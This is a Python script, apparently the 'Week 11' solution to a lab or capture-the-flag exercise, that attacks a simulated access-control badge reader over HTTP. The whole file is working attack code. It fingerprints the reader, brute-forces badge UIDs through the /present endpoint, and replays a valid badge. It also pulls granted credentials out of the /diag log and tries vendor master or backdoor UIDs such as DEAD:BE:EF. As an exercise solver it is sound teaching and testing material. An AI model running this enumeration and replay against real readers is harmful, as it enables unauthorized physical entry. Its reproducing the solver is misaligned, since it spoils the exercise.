#!/usr/bin/env python3
"""Week 11 solver — fingerprint, enumerate UID, replay, vendor master, diag dump."""
import json
import re
import socket
import time
import urllib.error
import urllib.parse
import urllib.request


BASE = "http://172.26.0.10"


def wait_tcp(host, port, timeout=120):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket.create_connection((host, port), timeout=2):
                return True
        except OSError:
            time.sleep(2)
    return False


def request(method, path, timeout=10):
    req = urllib.request.Request(BASE + path, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    wait_tcp("172.26.0.10", 80, 120)
    out = {}

    st, status_body = request("GET", "/status")
    out["status_http"] = st
    out["status_raw"] = status_body.strip()
    info = {}
    for line in status_body.splitlines():
        if ":" in line and not line.startswith("["):
            k, v = line.split(":", 1)
            info[k.strip()] = v.strip()
    out["reader_info"] = info

    valid_uid = ""
    tries = 0
    for i in range(256):
        tries = i + 1
        uid = "04A2:1B:%02X" % i
        st, body = request("POST", "/present?" + urllib.parse.urlencode({"uid": uid}))
        if st == 200:
            valid_uid = uid
            out["valid_badge_response"] = body.strip()
            break
    out["valid_badge_uid"] = valid_uid
    out["enumeration_tries"] = tries

    if valid_uid:
        st, body = request("POST", "/present?" + urllib.parse.urlencode({"uid": valid_uid}))
        out["replay_http"] = st
        out["replay_response"] = body.strip()

        st, diag = request("GET", "/diag?" + urllib.parse.urlencode({"uid": valid_uid}))
        out["diag_http"] = st
        # The reader logs every attempt (including our DENIED guesses); only
        # GRANTED entries are real replayable credentials.
        granted = set(re.findall(r"uid=([0-9A-F:]+)\s+result=GRANTED", diag))
        out["diag_granted_uids"] = sorted(granted)
        out["diag_extra_uids"] = sorted(
            u for u in granted if u != valid_uid and u != "DEAD:BE:EF"
        )
        out["diag_sample_line"] = next(
            (l.strip() for l in diag.splitlines() if "uid=" in l and "result=GRANTED" in l), ""
        )

    guesses = ["DEAD:BE:EF", "FF:FF:FF", "00:00:00", "AA:BB:CC", "DEAD:BEEF", "FFFF:FFFF"]
    backdoor = ""
    for g in guesses:
        st, body = request("POST", "/present?" + urllib.parse.urlencode({"uid": g}))
        if st == 200:
            backdoor = g
            out["backdoor_uid"] = g
            out["backdoor_response"] = body.strip()
            break
    if not backdoor:
        out["backdoor_uid"] = ""

    if backdoor:
        st, diag = request("GET", "/diag?" + urllib.parse.urlencode({"uid": backdoor}))
        out["backdoor_diag_http"] = st
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
